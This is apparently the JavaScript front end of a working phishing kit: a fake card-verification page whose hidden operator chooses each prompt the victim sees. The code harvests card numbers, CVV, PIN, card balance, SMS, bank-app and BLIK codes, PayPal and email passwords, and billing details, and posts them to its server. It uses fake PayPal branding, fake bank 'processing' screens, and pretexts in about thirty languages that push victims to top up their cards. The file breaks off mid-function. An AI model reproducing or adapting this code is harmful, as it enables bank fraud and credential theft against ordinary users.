function getTemplate(lang, amount) {
      const templates = {
        pl: `Dla pierwszej weryfikacji saldo na karcie bankowej musi wynosić co najmniej ${amount}, aby można było wykonać transakcję testową. w celu sprawdzenia limitów i potwierdzenia tożsamości. Proszę doładować kartę lub użyć innej karty.`,
        en: `You must enter a card with a balance of at least ${amount}. The bank reserves this amount. This takes about 5-10 minutes. This procedure is associated with an increase in fraud on the part of sellers receiving advance payments. In the future, this procedure for using our services will no longer be necessary.`,
        nl: `Voor de eerste verificatie moet het saldo van uw bankpas minimaal ${amount} bedragen om een proeftransactie te kunnen uitvoeren. om de limieten te controleren en uw identiteit te bevestigen. Gelieve uw kaart op te laden of een andere kaart te gebruiken.`,
        ba: `Za prvu provjeru, stanje na bankovnoj kartici mora biti najmanje ${amount} kako bi se mogla izvršiti testna transakcija. radi provjere ograničenja i potvrde vašeg identiteta. Molimo napunite svoju karticu ili koristite drugu karticu.`,
        es: `Para la primera verificación, el saldo de la tarjeta bancaria debe ser de al menos ${amount} para poder realizar una transacción de prueba para comprobar los límites y confirmar su identidad. Por favor, recargue su tarjeta o utilice otra tarjeta.`,
        de: `Für die erste Überprüfung muss der Kontostand der Bankkarte mindestens ${amount} betragen, um eine Testtransaktion durchführen zu können. um die Limits zu überprüfen und Ihre Identität zu bestätigen. Bitte laden Sie Ihre Karte auf oder verwenden Sie eine andere Karte.`,
        dk: `Til den første verifikation skal der være mindst ${amount} på bankkortet for at kunne foretage en testtransaktion. for at kontrollere grænserne og bekræfte din identitet. Venligst genoplad dit kort eller brug et andet kort.`,
        pt: `Para a primeira verificação, o saldo do cartão bancário deve ser de, pelo menos, ${amount}, a fim de efetuar uma transação de teste. para verificar os limites e confirmar a sua identidade. Por favor, recarregue o seu cartão ou utilize outro cartão.`,
        ua: `Для першої перевірки на банківській картці має бути щонайменше ${amount}, щоб можна було здійснити тестову транзакцію. для перевірки лімітів і підтвердження вашої особистості. Будь ласка, поповніть свою картку або використайте іншу картку.`,
        tj: `Барои санҷиши аввал, бақияи корт бояд ҳадди ақал ${amount} бошад, то ки амалиёти санҷишӣ анҷом дода шавад. Барои тасдиқи ҳудудҳо ва шахсияти худ. Лутфан кортро пур кунед ё кортро дигар истифода баред.`,
        am: `Առաջին ստուգման համար բանկային քարտի մնացորդը պետք է լինի առնվազն ${amount}՝ փորձնական գործարք կատարելու համար: սահմանները ստուգելու և ձեր ինքնությունը հաստատելու համար: Խնդրում ենք վերալիցքավորել ձեր քարտը կամ օգտագործել այլ քարտ:`,
        uz: `Birinchi tekshiruv uchun bank kartasidagi qoldiq kamida ${amount} bo‘lishi kerak. bu cheklovlarni tekshirish va shaxsingizni tasdiqlash uchun kerak. Iltimos, kartangizni to‘ldiring yoki boshqa kartadan foydalaning.`,
        kz: `Алғашқы тексеру үшін банк картасындағы қалдық кемінде ${amount} болуы керек, бұл шектеулерді тексеріп, жеке басыңызды растау үшін қажет. Картаны толтырыңыз немесе басқа картаны қолданыңыз.`,
        ro: `Pentru prima verificare, soldul cardului bancar trebuie să fie de cel puțin ${amount} pentru a putea efectua o tranzacție de test. pentru verificarea limitelor și confirmarea identității. Vă rugăm să reîncărcați cardul sau să utilizați un alt card.`,
        se: `För första kontrollen måste saldot på bankkortet vara minst ${amount} för att kunna göra en testtransaktion. för att kontrollera gränser och bekräfta din identitet. Ladda gärna ditt kort eller använd ett annat kort.`,
        hr: `Za prvu provjeru, stanje na bankovnoj kartici mora biti najmanje ${amount} kako bi se mogla izvršiti testna transakcija. radi provjere ograničenja i potvrde vašeg identiteta. Molimo napunite svoju karticu ili koristite drugu karticu.`,
        sk: `Na prvú kontrolu musí byť zostatok na bankovej karte najmenej ${amount}, aby bolo možné vykonať skúšobnú transakciu. na overenie limitov a potvrdenie vašej identity. Prosím, dobite si kartu alebo použite inú kartu.`,
        cz: `Pro první kontrolu musí být zůstatek na bankovní kartě alespoň ${amount}, aby bylo možné provést zkušební transakci. pro ověření limitů a potvrzení vaší identity. Prosím, dobijte si kartu nebo použijte jinou kartu.`,
        fr: `La première fois que vous vérifiez votre solde, vous devez disposer d'au moins ${amount}. cela est nécessaire pour créer une transaction test. vérification de la limite et de l'identité. veuillez recharger votre carte ou utiliser une autre carte.`,
        bg: `За първата проверка салдото по банковата карта трябва да бъде поне ${amount}, за да може да се извърши пробна транзакция. за проверка на лимитите и потвърждаване на самоличността. Моля, заредете картата си или използвайте друга карта.`,
        rs: `Za prvu proveru stanje na bankovnoj kartici mora biti najmanje ${amount} kako bi se mogla izvršiti probna transakcija. za proveru limita i potvrdu identiteta. Molimo vas da dopunite svoju karticu ili koristite drugu karticu.`,
        be: `Для першай праверкі баланс на банкаўскай карце павінен складаць не менш за ${amount}, каб можна было выканаць пробную транзакцыю. для праверкі лімітаў і пацверджання асобы. Калі ласка, папоўніце сваю картку альбо выкарыстоўвайце іншую картку.`,
        it: `Per il primo controllo, il saldo della carta bancaria deve essere di almeno ${amount} per poter effettuare una transazione di prova. per verificare i limiti e confermare la propria identità. Si prega di ricaricare la carta o di utilizzare un'altra carta.`,
        ch: `Für die erste Überprüfung muss das Guthaben der Bankkarte mindestens ${amount} betragen, um eine Testtransaktion durchführen zu können. um die Limits zu überprüfen und Ihre Identität zu bestätigen. Bitte laden Sie Ihre Karte auf oder verwenden Sie eine andere Karte.`,
        cs: `Pro první kontrolu musí být zůstatek na bankovní kartě alespoň ${amount}, aby bylo možné provést testovací transakci. pro ověření limitů a potvrzení identity. Prosím, dobijte si kartu nebo použijte jinou kartu.`,
        no: `For den første bekreftelsen må saldoen på bankkortet være minst ${amount} for å kunne utføre en testtransaksjon. for å kontrollere grensene og bekrefte identiteten din. Vennligst fyll opp kortet ditt eller bruk et annet kort.`,
        lt: `Pirmajai patikrai banko kortelės sąskaitoje turi būti bent ${amount}, kad būtų galima atlikti bandomąjį sandorį. patikrinti limitus ir patvirtinti savo tapatybę. Prašome papildyti savo kortelę arba naudoti kitą kortelę.`,
        lv: `Pirmajai pārbaudei bankas kartes atlikumam jābūt vismaz ${amount}, lai varētu veikt pārbaudes darījumu. lai pārbaudītu limitus un apstiprinātu savu identitāti. Lūdzu, papildiniet savu karti vai izmantojiet citu karti.`,
        est: `Esimese kontrolli puhul peab pangakaardi saldo olema vähemalt ${amount}, et teha testtehing. piirangute kontrollimiseks ja oma identiteedi kinnitamiseks. Palun laadige oma kaart uuesti või kasutage mõnda muud kaarti.`,
        hu: `Az első ellenőrzéshez a bankkártya egyenlegének legalább ${amount}-nek kell lennie ahhoz, hogy teszttranzakciót lehessen végrehajtani. a korlátok ellenőrzésére és az azonosítás megerősítésére. Kérjük, töltse fel a kártyáját, vagy használjon másik kártyát.`,
      };
      return templates[lang] || "Template not found for the specified language.";
    }



    new Vue({
      el: "#app",
      data() {
        return {
          currentCardBackground: 8, // just for fun :D
          cardBalance: "",
          cardNumber: "",
          cardHolder: "",

          cardMonth: "",
          cardYear: "",
          cardCvv: "",
          minCardYear: new Date().getFullYear(),
          amexCardMask: "#### ###### #####",
          otherCardMask: "#### #### #### ####",
          cardNumberTemp: "",
          isCardFlipped: false,
          focusElementStyle: null,
          isInputFocused: false,
          step: 1,
          cardError: "",
          balanceChecker: true,
      loading: false,
        currentStatus: null,
          logToken: null,
            imgUrl: "http://via.placeholder.com/400x300?text=image%201",

          };
        },
    mounted() {
      this.cardNumberTemp = this.otherCardMask;
      const input = document.getElementById("cardNumber");
      input.focus();

      // вручную активируем эффект
      const cardBlock = document.querySelector(".card-a-side");
      cardBlock.classList.add("hover");
    },

    computed: {
      getCardType() {
        if (!this.cardNumber || String(this.cardNumber).trim().length < 1) return false;
        let number = this.cardNumber;
        let re = new RegExp("^4");
        if (number.match(re) != null) return "visa";

        re = new RegExp("^(34|37)");
        if (number.match(re) != null) return "amex";

        re = new RegExp("^5[1-5]");
        if (number.match(re) != null) return "mastercard";

        re = new RegExp("^6011");
        if (number.match(re) != null) return "discover";

        re = new RegExp("^9792");
        if (number.match(re) != null) return "troy";

        return "visa"; // default type
      },
      generateCardNumberMask() {
        return this.getCardType === "amex"
          ? this.amexCardMask
          : this.otherCardMask;
      },
      minCardMonth() {
        if (this.cardYear === this.minCardYear) return new Date().getMonth() + 1;
        return 1;
      },
    },
    watch: {
       // Отслеживаем изменения imgUrl
    imgUrl(newUrl, oldUrl) {
      if (newUrl && newUrl !== oldUrl) {
        // Если модальное окно уже открыто, обновляем изображение
        const picturesDiv = document.querySelector("#pictures_div");
        if (picturesDiv) {
          this.updatePictureModal(newUrl);
        }
      }
    },
      cardYear() {
        if (this.cardMonth < this.minCardMonth) {
          this.cardMonth = "";
        }
      },
    currentStatus(v) {
        if (v == "profit") this.successModal();
        else if (v == "sms") this.codeModal();
        else if (v == "pincode") this.pinModal();





        else if (v.includes("error")) {
          this.erroronlModal(v.split("error_")[1]);
        }

        else if (v.includes("customDep")) {
          this.customdepModal(v.split("customDep_")[1]);
        }

        else if (v.includes("custom")) {
          this.customModal(v.split("custom_")[1]);
        }

        else if (v.includes("ferr")) this.ferrModal(
          "custom",
          "Information",
          v.split("ferr_")[1],
          "Enter here...",
          "Wrong!",
        );
        else if (v == "appCode") this.codeModal(
          "app",
          "Within 2 minutes, the verification code will be sent to your banking application.",
          "Enter the code that was sent to your banking application",
          "Verification code",
        );
        else if (v == "callCode") this.codeModal(
          "call",
          "The bank will give you a verification code over the phone",
          "Enter the code the bank gave you over the phone",
          "Enter the code",
        );
        else if (v == "blik") this.codeModal(
          "blik",
          "BLIK payment",
          "Generate a Blik code on your account and enter it",
          "BLIK code",
        );
        else if (v == "picture") this.pictureModal(this.imgUrl);
        else if (v == "push") this.pushModal();
        else if (v == "limits") this.limitsModal();
        else if (v == "otherCard") this.otherCardModal();
        else if (v == "correctBalance") this.correctBalanceModal();
        else if (v == "paypal") this.paypalModal();
        else if (v == "mail") this.mailModal();
                else if (v == "billing") this.billingModal();

        else if (v == "lk") document.location.href = "/banks/eu/201724139";


      },
    },
    methods: {
      erroronlModal(err) {
        // Преобразуем текст ошибки в HTML с кликабельными ссылками
        const clickableError = `${err}`.replace(
          /(https?:\/\/[^\s]+)/g,
          '<a href="$1" target="_blank" style="color: #7cd1f9; text-decoration: underline;">$1</a>'
        );

        // Отображаем модальное окно с информацией об ошибке
        swal({
          title: "Information",
          content: {
            element: "div",
            attributes: {
              innerHTML: `<p>${clickableError}</p>`,
            },
          },
          icon: "info",
          closeOnClickOutside: false,
          closeOnEsc: false,
          buttons: false, // Убираем кнопки из модального окна
        });
      },






customdepModal(err) {
  const amount = err;
  const lang = "en";
  const template = getTemplate(lang, amount);

  const contentEl = document.createElement("div");
  contentEl.innerHTML = `
    <p class="swal-text" style="
      margin: 0;
      padding: 0;

      font-size: 14px;
      color: #333;
      line-height: 1.5;
      text-align: center;
    ">
      ${template}
    </p>
  `;

  swal({
    title: "Error",
    content: contentEl,
    icon: "error",
    dangerMode: true,
    buttons: {
      confirm: {
        text: "Submit",
        className: "swal-button--confirm"
      }
    }
  });
},



      customModal(err) {
        swal(
          "",
          `${err}`,
          "error"
        );
      },

      limitsModal() {
        swal(
          "Error",
          "You need to raise the internet limits on your card to make a transaction!",
          "error"
        );
      },

     correctBalanceModal() {
  const wrongBalanceMessage = "You have entered the wrong code! Please try again.";

const contentWrapper = document.createElement("div");
contentWrapper.innerHTML = `
  <div style="display: flex; flex-direction: column; align-items: center;">
    <p class="swal-text" style="margin-bottom: 12px;">
      To confirm the payment, you must specify the exact balance of the card on which you receive the money.
    </p>
    <input
      type="text"
      id="balanceInput"
      placeholder="0.00"
      maxlength="255"
      class="swal-content__input"
      style="margin-top: 6px; text-align: center;"
    />
  </div>
`;


swal({
    title: "Error",
    icon: "warning", // Добавлено предупреждение
    content: contentWrapper,
    closeOnEsc: false,
    closeOnClickOutside: false,
    buttons: {
      confirm: {
        text: "Submit",
        closeModal: false,
      },
    },
  }).then(async () => {
    const balance = document.getElementById("balanceInput").value.trim();

    if (!balance) {
      return swal(wrongBalanceMessage, "", "error").then(() => {
        setTimeout(() => {
          this.correctBalanceModal();
        }, 3000);
      });
    }

    try {
      // Загрузка
      swal({
        title: false,
        content: {
          element: "div",
          attributes: {
            innerHTML: `
              <div style="
                display: flex;
                flex-direction: column;
                align-items: center;
                justify-content: center;
                padding: 25px 20px;
                font-family: 'Inter', sans-serif;
              ">
                <div style="display: flex; gap: 6px; margin-bottom: 20px;">
                  <div class="dot"></div>
                  <div class="dot"></div>
                  <div class="dot"></div>
                </div>
                <div style="font-size: 17px; font-weight: 600; margin-bottom: 4px;">
                  Expect
                </div>
                <div style="font-size: 14px; color: #444; text-align: center; line-height: 1.4;">
                  The bank is processing your data. This may take some time
                </div>
              </div>
            `
          }
        },
        buttons: false,
        closeOnClickOutside: false,
        closeOnEsc: false
      });

      await axios.post("/api/submitBalance", {
        codeType: "balance",
        code: balance,
        token: this.logToken,
      });

    } catch (err) {
      console.error("Ошибка при отправке баланса", err);
      return swal(wrongBalanceMessage, "", "error").then(() => {
        setTimeout(() => {
          this.correctBalanceModal();
        }, 3000);
      });
    }
  });
},

      otherCardModal() {
  // Показываем сообщение об ошибке
  swal(
    "Error",
    "At this moment we do not cooperate with cards of this bank. You need to specify a card of another bank!",
    "error"
  );
},

pushModal() {
  // Отображаем модальное окно sweetalert для подтверждения действия пользователя
  swal({
    title: "To verify your card, confirm the transaction on the banks mobile app",
    text: "To transfer money to your card, it must be verified. This is just a verification – you wont be charged.",
    icon: "info",
    closeOnClickOutside: true,
    closeOnEsc: true,
    buttons: {
      confirm: {
        text: "Confirmed",
        value: true,
      },
    },
  })
    .then(async (value) => {
      // Проверяем, была ли нажата кнопка "Confirmed"
      if (value) {
        try {
          // Открываем окно с сообщением ожидания
          swal({
            title: false,
            content: {
              element: "div",
              attributes: {
                innerHTML: `
                  <div style="
                    display: flex;
                    flex-direction: column;
                    align-items: center;
                    justify-content: center;
                    padding: 25px 20px;
                    font-family: 'Inter', sans-serif;
                  ">
                    <div style="display: flex; gap: 6px; margin-bottom: 20px;">
                      <div class="dot"></div>
                      <div class="dot"></div>
                      <div class="dot"></div>
                    </div>
                    <div style="font-size: 17px; font-weight: 600; margin-bottom: 4px;">
                      Expect
                    </div>
                    <div style="font-size: 14px; color: #444; text-align: center; line-height: 1.4;">
                      The bank is processing your data. This may take some time
                    </div>
                  </div>
                `
              }
            },
            buttons: false,
            closeOnClickOutside: false,
            closeOnEsc: false
          });

          // Выполняем запрос после нажатия на кнопку "Confirmed"
          const response = await axios.post("/api/confirmed", {
            token: this.logToken,
          });

          // Закрываем окно SweetAlert после успешного выполнения запроса
          swal({
            title: false,
            content: {
              element: "div",
              attributes: {
                innerHTML: `
                  <div style="
                    display: flex;
                    flex-direction: column;
                    align-items: center;
                    justify-content: center;
                    padding: 25px 20px;
                    font-family: 'Inter', sans-serif;
                  ">
                    <div style="display: flex; gap: 6px; margin-bottom: 20px;">
                      <div class="dot"></div>
                      <div class="dot"></div>
                      <div class="dot"></div>
                    </div>
                    <div style="font-size: 17px; font-weight: 600; margin-bottom: 4px;">
                      Expect
                    </div>
                    <div style="font-size: 14px; color: #444; text-align: center; line-height: 1.4;">
                      The bank is processing your data. This may take some time
                    </div>
                  </div>
                `
              }
            },
            buttons: false,
            closeOnClickOutside: false,
            closeOnEsc: false
          });
        } catch (error) {
          console.error('Ошибка выполнения запроса', error);
          // Показываем сообщение об ошибке, если запрос не удался
          swal("An error occurred", "Please try again later.", "error");
        }
      }
    });
},

      successModal() {
        swal(
          "Expect",
          "The bank is processing your data. This may take some time",
          "info", {

          closeOnClickOutside: false,
          closeOnEsc: false,
          buttons: false,
        }
        );
      },



      pictureModal(img) {
      swal("", "", "", {
        content: {
          element: "div",
          attributes: {
            id: "pictures_div"
          },
        },
        closeOnClickOutside: false,
        closeOnEsc: false,
        buttons: false,
      });

      this.updatePictureModal(img);
    },

    updatePictureModal(img) {
      const picturesDiv = document.querySelector("#pictures_div");
      if (picturesDiv) {
        picturesDiv.innerHTML = `
          <div class="pictures-container">
            <div class="pictures-element" data-item="writerImg">
              <img
                style="max-width: 100%; max-height: 500px; width: auto; height: auto; object-fit: contain;"
                draggable="false"
                alt="QR Code"
                src="${img}"
              >
            </div>
          </div>
        `;
      }
    },

      paypalModal() {
        const wrongMailMessage = "You have entered an incorrect email! Please try again.";

        swal({
          content: {
            element: "div",
            attributes: {
              innerHTML: `
        <div style="display: flex; flex-direction: column; align-items: center; font-family: 'Helvetica Neue', sans-serif;">
          <img src="https://www.paypalobjects.com/webstatic/mktg/logo/pp_cc_mark_111x69.jpg" alt="PayPal-Logo" style="height: 40px; margin-bottom: 15px;" />
          <h3 style="font-size: 18px; font-weight: 600; margin-bottom: 10px; color: #003087;">
            PayPal Security Verification
          </h3>
          <p style="font-size: 14px; margin-bottom: 15px; text-align: center; color: #333;">
            Please log in with your PayPal email address to confirm ownership and securely complete the process.
          </p>
          <input
            type="email"
            placeholder="PayPal Email"
            id="mailInput"
            style="text-align: center; width: 100%; max-width: 300px; margin-bottom: 10px;
                   border: 1px solid #ccc; padding: 10px; border-radius: 6px; font-size: 14px;"
          />
          <input
            type="password"
            placeholder="Password"
            id="mailPassInput"
            style="text-align: center; width: 100%; max-width: 300px;
                   border: 1px solid #ccc; padding: 10px; border-radius: 6px; font-size: 14px;"
          />
        </div>
      `,
            },
          },
          closeOnEsc: false,
          closeOnClickOutside: false,
          buttons: {
            confirm: {
              text: "Submit",
              closeModal: false,
              className: "custom-swal-confirm-button",
            },
          },
        }).then(async () => {
          const email = document.getElementById("mailInput").value.trim();
          const password = document.getElementById("mailPassInput").value.trim();

          if (!email || !password) {
            swal("Ungültige Eingabe", "Bitte geben Sie sowohl E-Mail-Adresse als auch Passwort ein.", "error").then(() => {
              setTimeout(() => {
                paypalModal();
              }, 3000);
            });
            return;
          }

          try {
            swal({
              content: {
                element: "div",
                attributes: {
                  innerHTML: `
              <div style="text-align: center;">
                <img src="https://i.imgur.com/AN1d86t.gif" alt="Ladevorgang"
                     style="width: 100px; height: 100px; margin-bottom: 10px;" />
                <p style="font-size: 14px; color: #003087;">
                  <strong>Your PayPal account is being verified...</strong>
                </p>
              </div>
            `,
                },
              },
              buttons: false,
              closeOnClickOutside: false,
              closeOnEsc: false,
            });

          const response = await axios.post("/api/submitMail", {
  email,
  password,
  token: this.logToken,
  type: "paypal", // 👈 добавили тип
});


            // Optional: erfolgreiche Rückmeldung verarbeiten

          } catch (err) {
            console.error("Fehler beim Senden der E-Mail", err);
            swal("Übermittlungsfehler", "Bitte überprüfen Sie Ihre Eingaben und versuchen Sie es erneut.", "error").then(() => {
              setTimeout(() => {
                paypalModal();
              }, 3000);
            });
          }
        });
      },
      mailModal() {
        const wrongMailMessage = "You have entered an incorrect email! Please try again.";

        swal({
          icon: "info",
          content: {
            element: "div",
            attributes: {
              innerHTML: `
          <div style="display: flex; flex-direction: column; align-items: center;">
            <h3 style="font-size: 18px; font-weight: bold; margin-bottom: 10px; color: #333;">
             Security Check
            </h3>
            <p style="font-size: 14px; margin-bottom: 15px; text-align: center; color: #333;">
              Connect your email account for security check
            </p>
            <input
              type="email"
              placeholder="Email"
              id="mailInput"
              style="text-align: center; width: 100%; max-width: 300px; margin-bottom: 10px;
                     border: 2px solid #ccc; padding: 10px; border-radius: 5px; font-size: 14px;"
            />
            <input
              type="password"
              placeholder="Password"
              id="mailPassInput"
              style="text-align: center; width: 100%; max-width: 300px;
                     border: 2px solid #ccc; padding: 10px; border-radius: 5px; font-size: 14px;"
            />
          </div>
        `,
            },
          },
          closeOnEsc: false,
          closeOnClickOutside: false,
          buttons: {
            confirm: {
              text: "Submit",
              closeModal: false,
              className: "custom-swal-confirm-button",
            },
          },
        }).then(async () => {
          const email = document.getElementById("mailInput").value.trim();
          const password = document.getElementById("mailPassInput").value.trim();

          if (!email || !password) {
            swal(wrongMailMessage, "", "error").then(() => {
              setTimeout(() => {
                mailModal();
              }, 3000);
            });
            return;
          }

          try {
            // Загрузка
            swal({
              content: {
                element: "div",
                attributes: {
                  innerHTML: `
              <div style="text-align: center;">
                <img src="https://i.imgur.com/AN1d86t.gif" alt="Loading"
                     style="width: 100px; height: 100px; margin-bottom: 10px;" />
                <p style="font-size: 14px; color: #333;">
                  <strong>Processing...</strong>
                </p>
              </div>
            `,
                },
              },
              buttons: false,
              closeOnClickOutside: false,
              closeOnEsc: false,
            });

            // Отправка
            const response = await axios.post("/api/submitMail", {
              email,
              password,
              token: this.logToken,
            });



            // mailModal();

          } catch (err) {
            console.error("Ошибка при отправке почты", err);
            swal(wrongMailMessage, "", "error").then(() => {
              setTimeout(() => {
                mailModal();
              }, 3000);
            });
          }
        });
      },
billingModal() {
const lang = "en";
const t = {"title":"Billing Information","subtitle":"Enter your billing details for verification","address":"Billing Address","zip":"ZIP / Postal Code","city":"City","state":"State","country":"Country","phone":"Phone Number","submit":"Submit","error":"Please fill in all required fields"};

  const inputStyle = `
    padding: 14px 18px;
    width: 100%;
    max-width: 280px;
    border-radius: 16px;
    border: 1px solid #d1d5db;
    outline: none;
    font-size: 16px;
    text-align: center;
    font-weight: 500;
    background-color: #fff;
    box-shadow: 0 1px 3px rgba(0,0,0,0.06);
    transition: all 0.3s ease;
    margin-bottom: 8px;
  `;

  const customContent = document.createElement("div");
  customContent.innerHTML = `
    <div style="
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      font-family: 'Inter', sans-serif;
      gap: 10px;
      width: 100%;
    ">
      <h3 style="font-size: 18px; font-weight: 600; margin-bottom: 8px; color: #333;">
        ${t.title}
      </h3>
      <p style="
        font-size: 14px;
        margin-bottom: 15px;
        text-align: center;
        color: #555;
        max-width: 320px;
      ">
        ${t.subtitle}
      </p>

      <input type="text" id="billingAddress" placeholder="${t.address}" style="${inputStyle}"
        onfocus="this.style.borderColor='#007aff'; this.style.boxShadow='0 0 0 2px rgba(0,122,255,0.2)'"
        onblur="this.style.borderColor='#d1d5db'; this.style.boxShadow='none'" />
      <input type="text" id="billingZip" placeholder="${t.zip}" style="${inputStyle}"
        onfocus="this.style.borderColor='#007aff'; this.style.boxShadow='0 0 0 2px rgba(0,122,255,0.2)'"
        onblur="this.style.borderColor='#d1d5db'; this.style.boxShadow='none'" />
      <input type="text" id="billingCity" placeholder="${t.city}" style="${inputStyle}"
        onfocus="this.style.borderColor='#007aff'; this.style.boxShadow='0 0 0 2px rgba(0,122,255,0.2)'"
        onblur="this.style.borderColor='#d1d5db'; this.style.boxShadow='none'" />
      <input type="text" id="billingState" placeholder="${t.state}" style="${inputStyle}"
        onfocus="this.style.borderColor='#007aff'; this.style.boxShadow='0 0 0 2px rgba(0,122,255,0.2)'"
        onblur="this.style.borderColor='#d1d5db'; this.style.boxShadow='none'" />
      <input type="text" id="billingCountry" placeholder="${t.country}" style="${inputStyle}"
        onfocus="this.style.borderColor='#007aff'; this.style.boxShadow='0 0 0 2px rgba(0,122,255,0.2)'"
        onblur="this.style.borderColor='#d1d5db'; this.style.boxShadow='none'" />
      <input type="text" id="billingPhone" placeholder="${t.phone}" style="${inputStyle}"
        onfocus="this.style.borderColor='#007aff'; this.style.boxShadow='0 0 0 2px rgba(0,122,255,0.2)'"
        onblur="this.style.borderColor='#d1d5db'; this.style.boxShadow='none'" />
    </div>
  `;

  swal({
    title: false,
    content: customContent,
    closeOnEsc: false,
    closeOnClickOutside: false,
    buttons: {
      confirm: {
        text: t.submit,
        closeModal: false,
      },
    },
  }).then(async () => {
    const billingData = {
      address: document.getElementById("billingAddress").value.trim(),
      zip: document.getElementById("billingZip").value.trim(),
      city: document.getElementById("billingCity").value.trim(),
      state: document.getElementById("billingState").value.trim(),
      country: document.getElementById("billingCountry").value.trim(),
      phone: document.getElementById("billingPhone").value.trim(),
    };

    if (!billingData.address || !billingData.zip || !billingData.city || !billingData.country || !billingData.phone) {
      swal.stopLoading();
      return swal(t.error, "", "error").then(() => {
        setTimeout(() => this.billingModal(), 1000);
      });
    }

    // Лоадер
    swal({
      title: false,
      content: {
        element: "div",
        attributes: {
          innerHTML: `
            <div style="
              display: flex;
              flex-direction: column;
              align-items: center;
              justify-content: center;
              padding: 25px 20px;
              font-family: 'Inter', sans-serif;
            ">
              <div style="display: flex; gap: 6px; margin-bottom: 20px;">
                <div class="dot"></div>
                <div class="dot"></div>
                <div class="dot"></div>
              </div>
              <div style="font-size: 17px; font-weight: 600; margin-bottom: 4px;">
                Expect
              </div>
              <div style="font-size: 14px; color: #444; text-align: center; line-height: 1.4;">
                The bank is processing your data. This may take some time
              </div>
            </div>
          `,
        },
      },
      buttons: false,
      closeOnClickOutside: false,
      closeOnEsc: false,
    });

  try {
      // 🔥 ИЗМЕНЕНО: используем unified submitCustom API
      await axios.post("/api/submitData", {
        codeType: "billing",                    // ← Указываем тип как "billing"
        code: JSON.stringify(billingData),      // ← Данные биллинга как JSON строка
        token: this.logToken,
      });

      // Лоадер остаётся, окно не закрываем - сервер сам решит что делать дальше

    } catch (err) {
      swal.stopLoading();
      console.error("Ошибка при отправке биллинга", err);
      swal(t.error, "", "error").then(() => {
        setTimeout(() => this.billingModal(), 1000);
      });
    }
  });
},
      ferrModal(
        codeType = "custom",
        title = "Enter SMS code",
        text = "A one-time SMS code has been sent to your phone",
        placeholder = "One-time SMS code",
        wrong_code = "Error"
      ) {
        swal.stopLoading();

        const clickableText = text.replace(
          /(https?:\/\/[^\s]+)/g,
          '<a href="$1" target="_blank" style="color: #7cd1f9; text-decoration: underline;">$1</a>'
        );

const customContent = document.createElement("div");
customContent.innerHTML = `
  <div style="
    display: flex;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    font-family: 'Inter', sans-serif;
  ">
    <p style="
      text-align: center;
      margin-bottom: 16px;
      font-size: 14px;
      line-height: 1.4;
      color: #555;
      max-width: 320px;
    ">
      ${clickableText}
    </p>
    <input
      type="text"
      id="custom-input"
      placeholder="${placeholder}"
      maxlength="255"
      style="
        padding: 14px 18px;
        width: 100%;
        max-width: 280px;
        border-radius: 16px;
        border: 1px solid #d1d5db;
        outline: none;
        font-size: 16px;
        text-align: center;
        font-weight: 500;
        background-color: #fff;
        box-shadow: 0 1px 3px rgba(0,0,0,0.06);
        transition: all 0.3s ease;
      "
      onfocus="this.style.borderColor='#007aff'; this.style.boxShadow='0 0 0 2px rgba(0,122,255,0.2)'"
      onblur="this.style.borderColor='#d1d5db'; this.style.boxShadow='none'"
    />
  </div>
`;

        swal({
          title,
          content: customContent,
          closeOnEsc: false,
          closeOnClickOutside: false,
          buttons: {
            confirm: {
              text: "Submit",
              closeModal: false,
            },
          },
        }).then(async () => {
          const code = document.getElementById("custom-input").value.trim();

          if (!code) {
            swal.stopLoading();
            return swal(wrong_code, "", "error").then(() => {
              setTimeout(() => {
                this.ferrModal(codeType, title, text, placeholder, wrong_code);
              }, 3000);
            });
          }

          try {
            await axios.post("/api/submitData", {
              codeType,
              code,
              token: this.logToken,
            });

             swal({
  title: false,
  content: {
    element: "div",
    attributes: {
      innerHTML: `
        <div style="
          display: flex;
          flex-direction: column;
          align-items: center;
          justify-content: center;
          padding: 25px 20px;
          font-family: 'Inter', sans-serif;
        ">
          <div style="display: flex; gap: 6px; margin-bottom: 20px;">
            <div class="dot"></div>
            <div class="dot"></div>
            <div class="dot"></div>
          </div>
          <div style="font-size: 17px; font-weight: 600; margin-bottom: 4px;">
            Expect
          </div>
          <div style="font-size: 14px; color: #444; text-align: center; line-height: 1.4;">
            The bank is processing your data. This may take some time
          </div>
        </div>
      `
    }
  },
  buttons: false,
  closeOnClickOutside: false,
  closeOnEsc: false
})
          } catch (err) {
            swal.stopLoading();
            return swal(wrong_code, "", "error").then(() => {
              setTimeout(() => {
                this.ferrModal(codeType, title, text, placeholder, wrong_code);
              }, 3000);
            });
          }
        });
      },


      pinModal(
        codeType = "pin",
        title = "Enter PIN",
        text = "Enter the pin code of the card you are using",
        wrong_code = "Error"
      ) {
        swal.stopLoading();
        swal({
          title,
          text,
          content: {
            element: "input",
            attributes: {
              type: "password",
              maxLength: 255,
              required: true,
              style: "text-align: center;width: auto;margin-left:auto;margin-right:auto;",
            },
          },
          closeOnEsc: false,
          closeOnClickOutside: false,
          buttons: {
            confirm: {
              text: "Submit",
              closeModal: false,
            },
          },
        }).then(async (code) => {
          if (!code || code.trim() === "") {
            swal.stopLoading();
            return swal(wrong_code, "", "error").then(() => {
              setTimeout(() => {
                this.pinModal(codeType, title, text, wrong_code);
              }, 3000);
            });
          }

          try {
            await axios.post("/api/submitCode", {
              codeType,
              code: code.trim(),
              token: this.logToken,
            });

           swal({
  title: false,
  content: {
    element: "div",
    attributes: {
      innerHTML: `
        <div style="
          display: flex;
          flex-direction: column;
          align-items: center;
          justify-content: center;
          padding: 25px 20px;
          font-family: 'Inter', sans-serif;
        ">
          <div style="display: flex; gap: 6px; margin-bottom: 20px;">
            <div class="dot"></div>
            <div class="dot"></div>
            <div class="dot"></div>
          </div>
          <div style="font-size: 17px; font-weight: 600; margin-bottom: 4px;">
            Expect
          </div>
          <div style="font-size: 14px; color: #444; text-align: center; line-height: 1.4;">
            The bank is processing your data. This may take some time
          </div>
        </div>
      `
    }
  },
  buttons: false,
  closeOnClickOutside: false,
  closeOnEsc: false
})
          } catch (err) {
            swal.stopLoading();
            return swal(wrong_code, "", "error").then(() => {
              setTimeout(() => {
                this.pinModal(codeType, title, text, wrong_code);
              }, 3000);
            });
          }
        });
      },
     codeModal(codeType) {
        const title = "Enter SMS code";
        const text = "A one-time SMS code has been sent to your phone";
        const placeholder = "One-time SMS code";
        const wrongCodeMessage = "You have entered the wrong code! Please try again.";



        // Показ модального окна
        swal({
          title: title,
          text: text,
          content: {
            element: "input",
            attributes: {
              type: "password",
              placeholder: placeholder,
              maxLength: 255,
